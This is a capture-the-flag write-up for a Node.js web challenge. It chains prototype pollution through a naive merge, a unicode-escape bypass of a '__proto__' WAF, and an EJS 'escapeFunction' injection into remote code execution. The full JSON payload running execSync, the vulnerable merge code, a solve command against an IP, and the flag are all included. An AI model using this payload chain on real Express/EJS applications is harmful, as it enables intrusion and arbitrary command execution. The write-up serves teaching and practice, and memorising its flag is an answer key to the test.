# SwiftNotes

## Category
Web

## Summary
`POST /api/settings` deep-merges the client's JSON into the logged-in user's
preferences. The merge helper is a naive recursive `for...in` walk with no
`__proto__` / `constructor` filtering, so a `__proto__` key redirects the
recursion into `Object.prototype` and globally pollutes the Node process.
OpenResty in front blocks the literal string `__proto__` anywhere in the body
(even as a value), but JSON `\u005f` escapes survive the WAF and decode to
`__proto__` inside `JSON.parse`.

The polluted key `view options` is picked up by EJS: Express passes the app
settings object to the template as `settings`, and EJS reads
`data.settings['view options']` through the prototype chain. Supplying
`{"client": true, "escapeFunction": "<js>"}` makes EJS 3.1.x prepend

```js
escapeFn = escapeFn || <escapeFunction.toString()>;   // attacker source!
```

to the compiled `Function` body. That is attacker-controlled JavaScript source
injection, i.e. RCE as `root` in the container. The injected code reads
`/data/flag.txt` (written by `entrypoint.sh` from `$FLAG`, then `unset FLAG`),
stores the output in the user's settings, and `/settings` renders the settings
object as JSON, leaking the flag.

The deployment puts every `swiftnotes_pid` cookie in its own `node server.js`
child process (see recovered `router.js`), so the pollution is confined to one
player's child and **the exploit must keep the same cookie jar** for the whole
chain.

## Steps
1. Recon: `GET /register` → `POST /register` creates a user and a session;
   `GET /notes` and `GET /settings` work after login. `/settings` renders the
   user's settings object as JSON; `POST /api/settings` merges a partial JSON
   body into it.
2. WAF probe: `{"__proto__":{"a":1}}` → `403 {"error":"request blocked by
   security policy"}`; the literal string is blocked even as a value.
   `{"\u005f\u005fproto\u005f\u005f":{"a":1}}` → `200`, and the key `a`
   subsequently shows up as an own property of the settings object — the
   merge's `for...in` copies inherited enumerable properties from
   `Object.prototype`, proving the pollution landed.
3. The vulnerable merge (recovered from `/app/utils/merge.js`):

   ```js
   function merge(target, source) {
     for (const key in source) {
       const value = source[key];
       if (value && typeof value === 'object' && !Array.isArray(value)) {
         if (!target[key] || typeof target[key] !== 'object') target[key] = {};
         merge(target[key], value);          // target['__proto__'] === Object.prototype
       } else {
         target[key] = value;
       }
     }
     return target;
   }
   ```

4. Pollute `view options` (escaped key to bypass the WAF):

   ```json
   {"\u005f\u005fproto\u005f\u005f":{"view options":{
       "client": true,
       "escapeFunction": "0;escapeFn=function(s){return s==null?'':String(s)};try{var cp=process.mainModule.require('child_process');locals.settings.cmd=cp.execSync('cat /data/flag.txt').toString()}catch(e){};1"
   }}}
   ```

   This request returns **500** — expected: once `Object.prototype['view
   options']` exists, the `for...in` loop sees the inherited key and merges the
   object into itself until `RangeError`; the pollution is already in place.
5. `GET /settings` re-compiles the template (`view cache: false`) and executes
   the injected line. `locals.settings` is the user's settings object on this
   render, so `locals.settings.cmd` persists and the page's JSON dump returns
   the flag.
6. Fresh rerun of `solve.py` reproduced the same flag.

### Notes / dead ends
- `outputFunctionName` is not usable: EJS ≥ 3.1.7 validates it as a JS
  identifier. `escapeFunction` + `client: true` is unvalidated and is injected
  verbatim through `.toString()`.
- The 500 on the pollution request is not a failure; do not retry it as an
  error. Do not "fix" the polluted `view options` before rendering.
- The solve must reuse the `swiftnotes_pid` / `connect.sid` cookie jar; a new
  jar gets a new child process with a clean `Object.prototype`.
- Rate limit: the router allows 10 new identities per IP per minute (429
  `too many requests, try again later`); `solve.py` backs off and retries.

## Reproduce
```bash
python3 Web/SwiftNotes/solve.py 144.217.91.111 3000
# [+] FLAG: CTF{...}
```

## Flag
CTF{5e038be14a277c1bf8b912e06de7d943}
